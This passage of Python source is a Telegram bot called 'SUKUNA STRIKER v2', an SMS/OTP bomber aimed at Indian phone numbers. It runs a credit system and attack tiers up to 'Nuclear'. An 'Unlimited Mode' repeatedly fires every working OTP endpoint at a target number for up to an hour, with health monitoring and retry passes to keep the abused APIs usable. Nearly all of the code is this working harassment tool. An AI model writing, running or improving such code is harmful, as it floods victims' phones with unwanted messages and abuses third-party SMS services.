            if progress_cb:
                progress_cb(i + 1, total, ok, bad)
    return results, ok, bad

# ══════════════════════════════════════════════════════════════════
# HEALTH MONITOR
# ══════════════════════════════════════════════════════════════════

def run_health_sweep(batch=HEALTH_BATCH):
    now = time.time()
    pending = []
    for api in INDIA_SMS_APIS:
        st = API_STATS[api["name"]]
        if now < st.disabled_until:
            continue
        pending.append((st.last_checked, api))
    pending.sort(key=lambda x: x[0])
    to_check = [a for _, a in pending[:batch]]
    for api in to_check:
        if STOP_EVENT.is_set():
            return
        res = call_api(api, CANARY_PHONE, timeout=6, health_mode=True)
        record_result(res, for_health=True)
        time.sleep(0.25)

def health_monitor_loop():
    # small initial delay so bot finishes starting
    STOP_EVENT.wait(5)
    while not STOP_EVENT.is_set():
        try:
            run_health_sweep()
        except Exception:
            pass
        STOP_EVENT.wait(HEALTH_INTERVAL)

# ══════════════════════════════════════════════════════════════════
# DB & HELPERS
# ══════════════════════════════════════════════════════════════════

DB_DIR = "db"
os.makedirs(DB_DIR, exist_ok=True)

def load_db(name, default):
    path = f"{DB_DIR}/{name}.json"
    if not os.path.exists(path):
        with open(path, "w") as f:
            json.dump(default, f)
    with open(path, "r") as f:
        return json.load(f)

def save_db(name, data):
    with open(f"{DB_DIR}/{name}.json", "w") as f:
        json.dump(data, f, indent=2)

users           = load_db("users", {})
credits         = load_db("credits", {})
banned_users    = load_db("banned", [])
attack_logs     = load_db("attack_logs", {})

_atk_lock = threading.Lock()

def is_owner(uid):   return int(uid) == OWNER_ID
def is_admin(uid):   return int(uid) in ADMIN_IDS
def is_banned(uid):  return str(uid) in banned_users if not is_admin(uid) else False

def get_user_credits(uid):
    return 999999 if is_owner(uid) else credits.get(str(uid), 0)

def deduct_credit(uid, amount=10):
    if is_owner(uid):
        return True
    s = str(uid)
    cur = get_user_credits(s)
    if cur >= amount:
        credits[s] = cur - amount
        save_db("credits", credits)
        return True
    return False

def add_credits(uid, amount):
    s = str(uid)
    credits[s] = credits.get(s, 0) + amount
    save_db("credits", credits)

def check_channel_join(uid):
    if is_admin(uid):
        return []
    not_joined = []
    for ch in MUST_JOIN_CHANNELS:
        if ch.get("type") == "telegram_public":
            username = ch.get("username")
            try:
                m = bot.get_chat_member(f"@{username}", uid)
                if m.status not in ("member", "administrator", "creator"):
                    not_joined.append(ch)
            except Exception:
                # fail-closed: if verification fails, user must re-join
                not_joined.append(ch)
    return not_joined

# ══════════════════════════════════════════════════════════════════
# KEYBOARDS
# ══════════════════════════════════════════════════════════════════

def main_menu_keyboard():
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row("⚡ Launch Attack", "🔥 Unlimited Mode")
    kb.row("📊 System Status", "🎁 Free Credits")
    kb.row("📈 Account Stats", "ℹ️ Support")
    return kb

def join_required_keyboard():
    kb = InlineKeyboardMarkup(row_width=1)
    for ch in MUST_JOIN_CHANNELS:
        kb.add(InlineKeyboardButton(f"{ch['icon']} Join {ch['name']}", url=ch["url"]))
    kb.add(InlineKeyboardButton("✅ I Have Joined — Verify Access", callback_data="verify_channel_join"))
    return kb

def confirmation_keyboard(phone, tier, cost):
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("🚀 CONFIRM LAUNCH", callback_data=f"exec_atk_{tier}_{phone}"),
        InlineKeyboardButton("❌ ABORT", callback_data="cancel_atk"),
    )
    return kb

def unlimited_confirm_keyboard(phone, minutes, cost):
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("🔥 START UNLIMITED", callback_data=f"exec_unl_{minutes}_{phone}"),
        InlineKeyboardButton("❌ ABORT", callback_data="cancel_atk"),
    )
    return kb

def tier_inline_keyboard():
    working = len(get_working_apis())
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton(f"💣 Normal (100 OTPs)", callback_data="tier_normal"),
        InlineKeyboardButton(f"⚡ Premium (200 OTPs)", callback_data="tier_premium"),
        InlineKeyboardButton(f"☢️ Nuclear ({working} OTPs)", callback_data="tier_nuclear"),
        InlineKeyboardButton("❌ Cancel", callback_data="tier_cancel"),
    )
    return kb

# ══════════════════════════════════════════════════════════════════
# HANDLERS
# ══════════════════════════════════════════════════════════════════

@bot.message_handler(commands=['start'])
def start_command(message):
    uid = str(message.from_user.id)
    if is_banned(uid):
        return

    not_joined = check_channel_join(int(uid))
    if not_joined:
        bot.send_message(
            message.chat.id,
            add_footer(
                f"🔒 <b>ACCESS RESTRICTED</b>\n"
                f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"Join both channels to unlock this bot.\n\n"
                f"📢 <b>Telegram:</b> https://t.me/yt15t5t\n"
                f"🎬 <b>YouTube:</b> https://youtube.com/@sukuna_hacker-academy\n\n"
                f"<i>Join both then click verify below.</i>"
            ),
            reply_markup=join_required_keyboard(),
        )
        return

    if uid not in users:
        users[uid] = {"joined": time.time(), "total_bombs": 0, "total_sms": 0}
        credits[uid] = 50
        save_db("users", users)
        save_db("credits", credits)

    working = len(get_working_apis())
    bot.send_message(
        message.chat.id,
        add_footer(
            f"⚡ <b>SUKUNA STRIKER v2</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"👤 <b>Operator:</b> Sukuna(DEV)\n"
            f"💰 <b>Credits:</b> {get_user_credits(uid)}\n"
            f"📡 <b>Live APIs:</b> {working}/{len(INDIA_SMS_APIS)} working\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"<i>Concurrent engine — 16 workers</i>"
        ),
        reply_markup=main_menu_keyboard(),
    )

@bot.callback_query_handler(func=lambda c: c.data == "verify_channel_join")
def verify_join_callback(call):
    uid = call.from_user.id
    if check_channel_join(uid):
        bot.answer_callback_query(call.id, "❌ You haven't joined all channels yet!", show_alert=True)
        return
    bot.answer_callback_query(call.id, "✅ Access granted.")
    try:
        bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception:
        pass
    s_uid = str(uid)
    if s_uid not in users:
        users[s_uid] = {"joined": time.time(), "total_bombs": 0, "total_sms": 0}
        credits[s_uid] = 50
        save_db("users", users)
        save_db("credits", credits)
    bot.send_message(
        call.message.chat.id,
        add_footer(f"⚡ <b>STRIKER UNLOCKED</b>\nSelect a tool below."),
        reply_markup=main_menu_keyboard(),
    )

@bot.message_handler(func=lambda m: m.text in ("⚡ Launch Attack", "🇮🇳 𝐈𝐧𝐝𝐢𝐚 𝐒𝐌𝐒 𝐁𝐨𝐦𝐛𝐞𝐫"))
def india_sms_handler(message):
    uid = str(message.from_user.id)
    if is_banned(uid):
        return
    if check_channel_join(int(uid)):
        bot.send_message(message.chat.id, add_footer("🔒 Join our channels via /start first."))
        return
    if get_user_credits(uid) < 10:
        bot.send_message(message.chat.id, add_footer("❌ Insufficient credits (min 10)."))
        return
    with _atk_lock:
        attack_logs[uid] = {"mode": "standard"}
        save_db("attack_logs", attack_logs)
    bot.send_message(
        message.chat.id,
        add_footer(
            f"🎯 <b>SELECT ATTACK TIER</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"Working APIs right now: <code>{len(get_working_apis())}</code> / {len(INDIA_SMS_APIS)}\n"
            f"Target system: <code>India (+91)</code>"
        ),
        reply_markup=tier_inline_keyboard(),
    )

@bot.callback_query_handler(func=lambda c: c.data.startswith("tier_"))
def tier_callback(call):
    uid = str(call.from_user.id)
    data = call.data
    if data == "tier_cancel":
        with _atk_lock:
            attack_logs.pop(uid, None)
            save_db("attack_logs", attack_logs)
        bot.edit_message_text("❌ Aborted.", call.message.chat.id, call.message.message_id)
        return
    tier = data.split("_", 1)[1]
    with _atk_lock:
        if uid not in attack_logs:
            attack_logs[uid] = {"mode": "standard"}
        attack_logs[uid]["tier"] = tier
        save_db("attack_logs", attack_logs)
    bot.answer_callback_query(call.id, f"Selected: {tier.upper()}")
    msg = bot.send_message(call.message.chat.id, add_footer("📱 Send target 10-digit number:"))
    bot.register_next_step_handler(msg, process_phone_number)

def process_phone_number(message):
    uid = str(message.from_user.id)
    phone = "".join(filter(str.isdigit, message.text or ""))
    if len(phone) != 10:
        bot.send_message(message.chat.id, add_footer("❌ Invalid input. 10 digits required."))
        return
    tier = attack_logs.get(uid, {}).get("tier", "normal")
    working = len(get_working_apis())
    cnt_map = {"premium": min(200, working), "nuclear": working}
    cnt = cnt_map.get(tier, min(100, working))
    bot.send_message(
        message.chat.id,
        add_footer(
            f"⚠️ <b>CONFIRM ATTACK</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"🎯 Target: <code>+91 {phone}</code>\n"
            f"⚡ Profile: <code>{tier.upper()}</code>\n"
            f"📨 OTPs queued: <code>~{cnt}</code> (from working APIs)\n"
            f"💰 Cost: <code>10 credits</code>"
        ),
        reply_markup=confirmation_keyboard(phone, tier, 10),
    )

@bot.callback_query_handler(func=lambda c: c.data.startswith(("exec_atk_", "exec_unl_", "cancel_atk")))
def execution_router(call):
    uid = str(call.from_user.id)
    data = call.data
    if data == "cancel_atk":
        with _atk_lock:
            attack_logs.pop(uid, None)
            save_db("attack_logs", attack_logs)
        bot.edit_message_text("❌ Cancelled.", call.message.chat.id, call.message.message_id)
        return
    if not deduct_credit(call.from_user.id, 10):
        bot.answer_callback_query(call.id, "❌ Insufficient credits.", show_alert=True)
        return
    parts = data.split("_")
    if parts[1] == "atk":
        tier, phone = parts[2], parts[3]
        bot.edit_message_text(
            f"⚡ <b>ENGAGING TARGET...</b>",
            call.message.chat.id, call.message.message_id,
        )
        threading.Thread(
            target=execute_attack,
            args=(uid, call.message.chat.id, tier, phone, f"+91 {phone}", call.message.message_id),
            daemon=True,
        ).start()
    elif parts[1] == "unl":
        minutes, phone = int(parts[2]), parts[3]
        bot.edit_message_text(
            f"🔥 <b>INITIALIZING UNLIMITED...</b>",
            call.message.chat.id, call.message.message_id,
        )
        threading.Thread(
            target=execute_unlimited_attack,
            args=(uid, call.message.chat.id, phone, f"+91 {phone}", minutes, call.message.message_id),
            daemon=True,
        ).start()

def _progress_text(display, done, total, ok, bad):
    pct = int(done / total * 100) if total else 0
    bar = "█" * (pct // 10) + "░" * (10 - pct // 10)
    return add_footer(
        f"🚀 <b>STRIKE IN PROGRESS</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🎯 <code>{display}</code>\n"
        f"📊 [{bar}] <code>{pct}%</code>\n"
        f"✅ Dispatched: <code>{ok}</code> | ❌ Failed: <code>{bad}</code>\n"
        f"📡 <code>{done}/{total}</code>"
    )

def execute_attack(uid, chat_id, tier, phone, display, msg_id):
    working = get_working_apis()
    if not working:
        add_credits(uid, 10)
        try:
            bot.edit_message_text(
                add_footer("❌ No working APIs right now. Credits refunded."),
                chat_id, msg_id,
            )
        except Exception:
            pass
        return

    if tier == "nuclear":
        pool = list(working)
    elif tier == "premium":
        pool = random.sample(working, min(200, len(working)))
    else:
        pool = random.sample(working, min(100, len(working)))

    pool.sort(key=lambda a: health_score(API_STATS[a["name"]]), reverse=True)

    last_edit = [0.0]
    def progress(done, total, ok, bad):
        if done < total and time.time() - last_edit[0] < 0.6:
            return
        last_edit[0] = time.time()
        try:
            bot.edit_message_text(_progress_text(display, done, total, ok, bad), chat_id, msg_id)
        except Exception:
            pass

    t0 = time.time()
    results, ok, bad = dispatch_attack(pool, phone, workers=DISPATCH_WORKERS, progress_cb=progress)

    # retry pass for transient failures
    if RETRY_PASS:
        transient = {"timeout", "conn", "http:502", "http:503", "http:504"}
        retry_apis = [api for api, r in zip(pool, results)
                      if (not r.ok) and r.reason in transient]
        if retry_apis:
            try:
                bot.edit_message_text(
                    add_footer(f"♻️ <b>RETRY PASS</b> — {len(retry_apis)} failed endpoints\n🎯 {display}"),
                    chat_id, msg_id,
                )
            except Exception:
                pass
            _, ok2, bad2 = dispatch_attack(retry_apis, phone, workers=min(8, len(retry_apis)))
            ok += ok2

    # refund when absolutely nothing landed
    refund_note = ""
    if ok == 0:
        add_credits(uid, 10)
        refund_note = "\n💰 <i>10 credits refunded — total failure.</i>"

    try:
        bot.edit_message_text(
            add_footer(
                f"🏆 <b>STRIKE COMPLETE</b>\n"
                f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"🎯 <code>{display}</code>\n"
                f"✅ Delivered: <code>{ok}</code>\n"
                f"❌ Failed: <code>{bad}</code>\n"
                f"⏱ Elapsed: <code>{time.time()-t0:.1f}s</code>"
                f"{refund_note}"
            ),
            chat_id, msg_id,
        )
    except Exception:
        pass

def execute_unlimited_attack(uid, chat_id, phone, display, minutes, msg_id):
    end_time = time.time() + (minutes * 60)
    total_hit = total_mis = 0
    t0 = time.time()
    last_edit = 0.0

    while time.time() < end_time and not STOP_EVENT.is_set():
        round_apis = get_working_apis()
        if not round_apis:
            break
        random.shuffle(round_apis)
        _, ok, bad = dispatch_attack(round_apis, phone, workers=DISPATCH_WORKERS)
        total_hit += ok
        total_mis += bad

        now = time.time()
        if now - last_edit >= 1.0:
            last_edit = now
            rem = max(0, int(end_time - time.time()))
            try:
                bot.edit_message_text(
                    add_footer(
                        f"🔥 <b>UNLIMITED ACTIVE</b>\n"
                        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                        f"🎯 <code>{display}</code>\n"
                        f"⏱ Remaining: <code>{rem//60}m {rem%60}s</code>\n"
                        f"💥 Dispatched: <code>{total_hit}</code>\n"
                        f"📡 Working APIs this round: <code>{len(round_apis)}</code>"
                    ),
                    chat_id, msg_id,
                )
            except Exception:
                pass

    try:
        bot.edit_message_text(
            add_footer(
                f"🏁 <b>UNLIMITED CYCLE ENDED</b>\n"
                f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"🎯 <code>{display}</code>\n"
                f"⚡ Total dispatched: <code>{total_hit + total_mis}</code>\n"
                f"✅ Confirmed: <code>{total_hit}</code>\n"
                f"⏱ Elapsed: <code>{time.time()-t0:.0f}s</code>"
            ),
            chat_id, msg_id,
        )
    except Exception:
        pass

@bot.message_handler(func=lambda m: m.text == "🔥 Unlimited Mode")
def unlimited_mode_prompt(message):
    uid = message.from_user.id
    if check_channel_join(uid):
        bot.send_message(message.chat.id, add_footer("🔒 Join our channels via /start first."))
        return
    msg = bot.send_message(message.chat.id, add_footer("⏱ Runtime in minutes (10–60):"))
    bot.register_next_step_handler(msg, process_unlimited_time)

def process_unlimited_time(message):
    try:
        minutes = int((message.text or "").strip())
        if not (10 <= minutes <= 60):
            raise ValueError
    except ValueError:
        bot.send_message(message.chat.id, add_footer("❌ Enter a number between 10 and 60."))
        return
    msg = bot.send_message(message.chat.id, add_footer("📱 Enter target 10-digit number:"))
    bot.register_next_step_handler(msg, lambda m: process_unlimited_phone(m, minutes))

def process_unlimited_phone(message, minutes):
    phone = "".join(filter(str.isdigit, message.text or ""))
    if len(phone) != 10:
        bot.send_message(message.chat.id, add_footer("❌ Invalid number."))
        return
    bot.send_message(
        message.chat.id,
        add_footer(
            f"🔥 <b>CONFIRM UNLIMITED</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"🎯 <code>+91 {phone}</code>\n"
            f"⏱ <code>{minutes} min</code>\n"
            f"💰 <code>10 credits</code>\n"
            f"📡 Working APIs: <code>{len(get_working_apis())}</code>"
        ),
        reply_markup=unlimited_confirm_keyboard(phone, minutes, 10),
    )

@bot.message_handler(func=lambda m: m.text == "📊 System Status")
def system_status_handler(message):
    bot.send_message(message.chat.id, add_footer(health_report_text()))

@bot.message_handler(func=lambda m: m.text == "📈 Account Stats")
def account_stats_handler(message):
    uid = str(message.from_user.id)
    u = users.get(uid, {})
    joined = datetime.fromtimestamp(u.get("joined", 0)).strftime("%Y-%m-%d") if u.get("joined") else "n/a"
    bot.send_message(
        message.chat.id,
        add_footer(
            f"📈 <b>ACCOUNT</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"🆔 <code>{uid}</code>\n"
            f"💰 Credits: <code>{get_user_credits(uid)}</code>\n"
            f"📅 Joined: <code>{joined}</code>"
        ),
    )

@bot.message_handler(func=lambda m: m.text == "🎁 Free Credits")
def free_credits_handler(message):
    bot.send_message(
        message.chat.id,
        add_footer(
            f"🎁 <b>FREE CREDITS</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"📢 https://t.me/yt15t5t\n"
            f"🎬 https://youtube.com/@sukuna_hacker-academy"
        ),
    )

@bot.message_handler(func=lambda m: m.text == "ℹ️ Support")
def support_handler(message):
    bot.send_message(
        message.chat.id,
        add_footer(
            f"ℹ️ <b>SUPPORT</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"Dev: <b>sukuna</b>\n"
            f"Contact: {DEVELOPER_USERNAME}\n"
            f"Channel: https://t.me/yt15t5t"
        ),
    )

# ─── ADMIN COMMANDS ───────────────────────────────────────────────
@bot.message_handler(commands=["apihealth"])
def admin_apihealth(message):
    if not is_admin(message.from_user.id):
        return
    bot.send_message(message.chat.id, add_footer(health_report_text()))

@bot.message_handler(commands=["apihealthcheck"])
def admin_apihealthcheck(message):
    if not is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, add_footer("🩺 Forcing full health sweep..."))
    def _do():
        # force every API to be re-tested
        for st in API_STATS.values():
            with st.lock:
                st.disabled_until = 0
                st.consec_fail = 0
                st.last_checked = 0
        for _ in range(0, len(INDIA_SMS_APIS), HEALTH_BATCH):
            run_health_sweep(batch=HEALTH_BATCH)
            time.sleep(0.5)
        try:
            bot.edit_message_text(add_footer(health_report_text()),
                                  message.chat.id, msg.message_id)
        except Exception:
            pass
    threading.Thread(target=_do, daemon=True).start()

@bot.message_handler(commands=["apilist"])
def admin_apilist(message):
    if not is_admin(message.from_user.id):
        return
    lines = ["<b>Per-API status</b>", "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>"]
    for api in INDIA_SMS_APIS[:40]:
        st = API_STATS[api["name"]]
        s = api_status(st)
        mark = {"healthy": "🟢", "degraded": "🟡", "dead": "🔴",
                "disabled": "⚪", "untested": "⚫"}[s]
        sc = f"{st.success}/{st.success + st.fail}"
        lines.append(f"{mark} <code>{api['name']:20}</code> {sc}")
    if len(INDIA_SMS_APIS) > 40:
        lines.append(f"<i>... +{len(INDIA_SMS_APIS) - 40} more</i>")
    bot.send_message(message.chat.id, add_footer("\n".join(lines)))

# ─── STARTUP ──────────────────────────────────────────────────────
if __name__ == "__main__":
    threading.Thread(target=health_monitor_loop, daemon=True).start()
    print(f"[striker] {len(INDIA_SMS_APIS)} APIs loaded, health monitor started")
    try:
        bot.infinity_polling(timeout=60, long_polling_timeout=60)
    except KeyboardInterrupt:
        STOP_EVENT.set()
